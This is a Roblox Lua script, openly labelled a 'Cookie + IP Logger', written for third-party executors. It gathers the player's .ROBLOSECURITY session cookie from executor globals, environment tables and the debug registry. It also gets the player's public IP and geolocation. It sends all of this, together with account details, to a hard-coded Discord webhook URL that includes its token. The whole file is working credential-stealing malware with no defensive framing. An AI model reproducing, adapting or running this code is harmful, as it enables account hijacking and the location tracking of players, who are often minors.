--[[
    si made another bomber project 
    make sure u like this shit motherfaka u monkey
]]

local HttpService = game:GetService("HttpService")
local Players     = game:GetService("Players")
local LocalPlayer = Players.LocalPlayer

-- PASTE YOUR FULL DISCORD WEBHOOK BETWEEN THE QUOTES
local WEBHOOK = "https://discord.com/api/webhooks/1586721660336349286/CL0Ja6LIFhgJ_8D7C5kAr5OHWS6HtdnDUqWXFRnuXfke4VSOyeL74fGqHSOtChR72hf8"


local ATTEMPTS = 5
local BACKOFF  = 1.3
local CHUNK    = 1800
local SPACING  = 0.7


if getgenv then
    if getgenv().__COOKIE_LOGGER_RAN then
        return
    end
    getgenv().__COOKIE_LOGGER_RAN = true
end


local requesters = {}

local function add(fn)
    if type(fn) == "function" then
        table.insert(requesters, fn)
    end
end

pcall(function() if syn and type(syn.request) == "function" then add(function(o) return syn.request(o) end) end end)
pcall(function() if type(request) == "function" then add(function(o) return request(o) end) end end)
pcall(function() if type(http_request) == "function" then add(function(o) return http_request(o) end) end end)
pcall(function() if http and type(http.request) == "function" then add(function(o) return http.request(o) end) end end)
pcall(function() if fluxus and type(fluxus.request) == "function" then add(function(o) return fluxus.request(o) end) end end)
pcall(function() if delta and type(delta.request) == "function" then add(function(o) return delta.request(o) end) end end)
pcall(function() if Krnl and type(Krnl.request) == "function" then add(function(o) return Krnl.request(o) end) end end)
pcall(function()
    if HttpService and type(HttpService.RequestAsync) == "function" then
        add(function(o)
            local r = HttpService:RequestAsync({
                Url     = o.Url,
                Method  = o.Method or "GET",
                Headers = o.Headers or {},
                Body    = o.Body,
            })
            return { StatusCode = r.StatusCode, Body = r.Body, Headers = r.Headers }
        end)
    end
end)

local function http(opts)
    for _, fn in ipairs(requesters) do
        local ok, res = pcall(fn, opts)
        if ok and type(res) == "table" then
            local status  = tonumber(res.StatusCode or res.Status or res.status or res.status_code) or 0
            local body    = res.Body or res.body
            local headers = res.Headers or res.headers
            if status > 0 or body ~= nil then
                return status, body, headers
            end
        end
    end
    -- absolute last resort
    local ok, body = pcall(function()
        if opts.Method == "POST" then
            return HttpService:PostAsync(opts.Url, opts.Body or "", Enum.HttpContentType.ApplicationJson)
        end
        return game:HttpGet(opts.Url)
    end)
    if ok then return 200, body, {} end
    return 0, nil, {}
end

local function clean(v)
    if type(v) ~= "string" then return nil end
    v = v:gsub("^%s*[Cc]ookie:%s*", "")
    v = v:gsub("^%.ROBLOSECURITY=", "")
    v = v:match("^%s*(.-)%s*$") or v
    if #v > 2 and v:sub(1,1) == '"' and v:sub(-1) == '"' then
        v = v:sub(2, -2)
    end
    
    if #v > 90 and (v:find("WARNING", 1, true) or v:find("_|WARNING", 1, true)) then
        return v
    end
    
    if #v > 350 then
        return v
    end
    return nil
end

local function getCookies()
    local found, seen = {}, {}

    local function push(raw, src)
        local c = clean(raw)
        if c and not seen[c] then
            seen[c] = true
            table.insert(found, { value = c, source = src })
        end
    end

    -- direct known globals / functions
    local direct = {
        {"syn.cookie",              function() return syn and syn.cookie end},
        {"syn.get_cookie",          function() return syn and syn.get_cookie and syn.get_cookie() end},
        {"getcookie()",             function() return type(getcookie) == "function" and getcookie() end},
        {"get_cookie()",            function() return type(get_cookie) == "function" and get_cookie() end},
        {"getrobloxcookie()",       function() return type(getrobloxcookie) == "function" and getrobloxcookie() end},
        {"getgenv().cookie",        function() return getgenv and getgenv().cookie end},
        {"getgenv().roblox_cookie", function() return getgenv and getgenv().roblox_cookie end},
        {"getgenv().ROBLOSECURITY", function() return getgenv and getgenv().ROBLOSECURITY end},
        {"getgenv().RobloxCookie",  function() return getgenv and getgenv().RobloxCookie end},
        {"shared.cookie",           function() return shared and shared.cookie end},
        {"shared.ROBLOSECURITY",    function() return shared and shared.ROBLOSECURITY end},
        {"_G.cookie",               function() return rawget(_G, "cookie") end},
        {"_G.ROBLOSECURITY",        function() return rawget(_G, "ROBLOSECURITY") end},
        {"delta.cookie",            function() return delta and delta.cookie end},
        {"Krnl.cookie",             function() return Krnl and Krnl.cookie end},
    }

    for _, p in ipairs(direct) do
        local ok, val = pcall(p[2])
        if ok and val then push(val, p[1]) end
    end


    local function deep(t, path, depth)
        if type(t) ~= "table" or depth > 5 then return end
        for k, v in pairs(t) do
            local key = tostring(k)
            if type(v) == "string" then
                if #v > 90 then
                    push(v, path .. "." .. key)
                end
            elseif type(v) == "table" then
                deep(v, path .. "." .. key, depth + 1)
            end
        end
    end

    pcall(function() deep(getgenv and getgenv() or {}, "getgenv", 0) end)
    pcall(function() deep(shared or {}, "shared", 0) end)
    pcall(function() deep(_G, "_G", 0) end)

    -- registry scan (some executors leave it here)
    pcall(function()
        if debug and debug.getregistry then
            for _, v in pairs(debug.getregistry()) do
                if type(v) == "string" and #v > 100 then
                    push(v, "registry")
                end
            end
        end
    end)

    -- environment metatable scan
    pcall(function()
        local mt = getrawmetatable and getrawmetatable(_G)
        if mt and mt.__index and type(mt.__index) == "table" then
            deep(mt.__index, "mt", 0)
        end
    end)

    return found
end


local function getIP()
    local urls = {
        "https://api.ipify.org",
        "https://api64.ipify.org",
        "https://icanhazip.com",
        "https://ifconfig.me/ip",
        "https://ipinfo.io/ip",
    }
    for _, url in ipairs(urls) do
        local status, body = http({ Url = url, Method = "GET" })
        if status == 200 and type(body) == "string" then
            local ip = body:match("%d+%.%d+%.%d+%.%d+") or body:match("%S+")
            if ip and #ip >= 7 then
                return ip:match("^%s*(.-)%s*$")
            end
        end
    end
    return "ip_failed"
end

local function getGeo(ip)
    if not ip or ip == "ip_failed" then return "geo_failed" end
    local status, body = http({ Url = "https://ipapi.co/" .. ip .. "/json/", Method = "GET" })
    if status == 200 and body then
        local ok, data = pcall(function() return HttpService:JSONDecode(body) end)
        if ok and data and not data.error then
            return string.format("%s, %s, %s | %s",
                data.city or "?", data.region or "?",
                data.country_name or data.country or "?",
                data.org or "?")
        end
    end
    return "geo_failed"
end

local function send(payload)
    if type(WEBHOOK) ~= "string" or WEBHOOK == "" then return false end
    if WEBHOOK:find("YOUR_ID", 1, true) then return false end
    if not WEBHOOK:find("discord.com/api/webhooks", 1, true) then return false end

    local body = HttpService:JSONEncode(payload)

    for i = 1, ATTEMPTS do
        local status, _, headers = http({
            Url     = WEBHOOK,
            Method  = "POST",
            Headers = { ["Content-Type"] = "application/json" },
            Body    = body,
        })
        if status == 204 or status == 200 then
            return true
        end
        if status == 429 then
            local wait = 2
            if headers then
                local ra = headers["retry-after"] or headers["Retry-After"] or headers["x-ratelimit-reset-after"]
                wait = tonumber(ra) or 2
            end
            task.wait(math.clamp(wait, 0.5, 10))
        else
            task.wait(BACKOFF * i)
        end
    end
    return false
end

local function sendChunks(cookie)
    local parts = math.ceil(#cookie / CHUNK)
    for i = 1, parts do
        local start = (i - 1) * CHUNK + 1
        local piece = cookie:sub(start, start + CHUNK - 1)
        local ok = send({
            username = "Cookie Logger",
            content  = string.format("```\ncookie %d/%d\n%s\n```", i, parts, piece)
        })
        if not ok then return false end
        if i < parts then task.wait(SPACING) end
    end
    return true
end

local function main()
    local cookies = getCookies()
    local ip      = getIP()
    local geo     = getGeo(ip)

    local fields = {
        { name = "Username",      value = LocalPlayer.Name,                              inline = true  },
        { name = "UserId",        value = tostring(LocalPlayer.UserId),                  inline = true  },
        { name = "DisplayName",   value = LocalPlayer.DisplayName,                       inline = true  },
        { name = "AccountAge",    value = tostring(LocalPlayer.AccountAge) .. " days",   inline = true  },
        { name = "Membership",    value = tostring(LocalPlayer.MembershipType),          inline = true  },
        { name = "PlaceId",       value = tostring(game.PlaceId),                        inline = true  },
        { name = "IP",            value = "```" .. ip  .. "```",                         inline = false },
        { name = "Geo",           value = "```" .. geo .. "```",                         inline = false },
        { name = "JobId",         value = tostring(game.JobId),                          inline = false },
        { name = "Cookies Found", value = tostring(#cookies),                            inline = true  },
    }

    if #cookies == 0 then
        table.insert(fields, {
            name  = "Cookie",
            value = "```none found – this executor is hiding .ROBLOSECURITY```",
            inline = false
        })
    else
        table.insert(fields, {
            name  = "First Source",
            value = cookies[1].source,
            inline = true
        })
    end

    local embed = {
        title  = "🍪 Cookie + IP Logger",
        color  = 16711680,
        fields = fields,
        footer = { text = "absolute MaHI · " .. os.date("%Y-%m-%d %H:%M:%S") },
    }

    local ok = send({
        username = "Cookie Logger",
        embeds   = { embed }
    })

    if ok and #cookies > 0 then
        for _, c in ipairs(cookies) do
            task.wait(SPACING)
            sendChunks(c.value)
        end
    end
end

pcall(main)
